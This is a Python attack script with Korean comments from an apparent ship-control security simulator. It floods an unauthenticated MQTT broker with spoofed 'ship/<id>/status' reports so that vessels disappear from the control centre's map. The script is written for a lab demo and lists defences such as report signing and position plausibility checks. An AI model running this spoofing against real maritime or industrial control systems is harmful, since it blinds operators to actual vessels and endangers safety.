"""
통신 교란 — 보고 위조로 관제 화면에서 선박 소거 (A·B 사라짐) — PART B(통신 중계 계층) · 찬민
=================================================================================
MITRE ATT&CK for ICS : T0856 (Spoof Reporting Message) · T0832 (Manipulation of View)
STRIDE               : Spoofing  (→ 관제 가시성 상실, Denial of View)

[취약 원리]
  브로커가 익명 접속을 허용(allow_anonymous true)하고, 선박 상태 보고 ship/<id>/status 에
  발신자 인증이 없다. ROC(8080)는 받은 보고를 그대로 믿고 그 좌표에 배를 그린다
  (지도에서 marker.setLatLng([lat,lon])). 따라서 '진짜 선박 id'로 화면 밖 좌표를
  진짜 배(≈2Hz)보다 훨씬 빠르게(기본 40Hz) 덮어쓰면, ROC가 가진 '마지막 위치'가
  공격자 값이 되어 배가 지도 밖으로 밀려나 사라진다.

[피해]
  관제사가 ship_a·ship_b 를 지도에서 볼 수 없게 된다(위치 상실 = 관제 블라인드).
  배는 여전히 항행 중이지만 ROC 화면에서는 '없는 배'가 된다. 공격을 멈추면
  진짜 보고가 다시 들어와 1초 내 제자리로 복귀한다.

[대책]
  · 보고 서명/인증(HMAC 등)으로 '정상 선박 보고'만 신뢰     ← 근본 대책
  · ROC 측 위치 타당성·급변 검사(직전 위치 대비 과도 점프 거부)
  · GCS(8082)의 GPS 교차검증: 보고 위치 vs 센서 실제 위치 Δ로 '불일치' 탐지(= 현재 구현된 탐지)
  ※ 화이트리스트(④)·망 분리는 이 공격을 못 막는다 — '진짜 선박 id'를 위조하기 때문.

※ 시뮬레이터(docker shipnet) 안에서만 동작. 반드시 attacker 컨테이너에서 실행한다.
※ attacker/ 스크립트 변경 후에는 꼭 이미지 재빌드:  docker compose build attacker

  실행:
    docker compose run --rm attacker python attacker/b_blackout.py
    docker compose run --rm attacker python attacker/b_blackout.py --seconds 25 --hz 40
    docker compose run --rm attacker python attacker/b_blackout.py --ships ship_a --lat 0 --lon 0
"""
import os
import json
import time
import argparse

import paho.mqtt.client as mqtt
import c_common as cc


def fake_report(ship_id, lat, lon):
    """진짜 보고와 같은 형식의 가짜 상태. 핵심은 (lat,lon)로 배를 화면 밖으로 보내는 것."""
    return {
        "ship_id": ship_id,
        "lat": round(lat, 6),
        "lon": round(lon, 6),
        "heading": 0.0,
        "speed": 0.0,
        "rudder": 0,
        "rpm": 0,
        "mode": "auto",
        "cmd_source": "spoof",     # 정상 보고엔 없는 표식(시연 분석용)
        "ts": time.time(),
    }


def run(ships, seconds, hz, lat, lon):
    interval = 1.0 / hz if hz > 0 else 0.025
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker-b-blackout")
    c.connect(cc.BROKER_HOST, cc.BROKER_PORT, 60)
    c.loop_start()

    print(f"[통신 교란·보고 위조] 대상 {ships} → 위치 ({lat},{lon})로 덮어쓰기 "
          f"· {hz}Hz · {seconds}s", flush=True)
    print(f"           진짜 배(≈2Hz)보다 빠르게 ship/<id>/status 를 위조 → ROC 지도에서 밀려나 사라짐.", flush=True)

    end = time.time() + seconds
    n = 0
    try:
        while time.time() < end:
            for sid in ships:
                c.publish(f"ship/{sid}/status", json.dumps(fake_report(sid, lat, lon)))
                n += 1
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[통신 교란·보고 위조] 사용자 중단", flush=True)

    c.loop_stop()
    c.disconnect()
    print(f"[통신 교란·보고 위조] 종료 — 총 {n:,}건 위조 보고. "
          f"공격을 멈추면 A·B는 진짜 보고로 1초 내 제자리 복귀.", flush=True)
    return {"attack": "blackout_spoof", "ships": ships, "hz": hz,
            "spoof_pos": [lat, lon], "sent": n}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="통신 교란 — 보고 위조로 ROC 화면에서 선박 소거")
    ap.add_argument("--ships", default="ship_a,ship_b", help="소거할 선박 id (쉼표구분)")
    ap.add_argument("--seconds", type=int, default=20, help="공격 지속 시간(초)")
    ap.add_argument("--hz", type=float, default=40.0, help="위조 보고 주파수(Hz) — 진짜 2Hz보다 빠르게")
    ap.add_argument("--lat", type=float, default=0.0, help="덮어쓸 위도(기본 0 = 화면 밖)")
    ap.add_argument("--lon", type=float, default=0.0, help="덮어쓸 경도(기본 0 = 화면 밖)")
    # (호환) 과거 flood 인자 — 받기만 하고 무시해 b_measure 등 기존 호출을 깨지 않음
    ap.add_argument("--procs", type=int, default=None, help=argparse.SUPPRESS)
    ap.add_argument("--conns", type=int, default=None, help=argparse.SUPPRESS)
    ap.add_argument("--size", type=int, default=None, help=argparse.SUPPRESS)
    a = ap.parse_args()
    ships = [s.strip() for s in a.ships.split(",") if s.strip()]
    run(ships, a.seconds, a.hz, a.lat, a.lon)
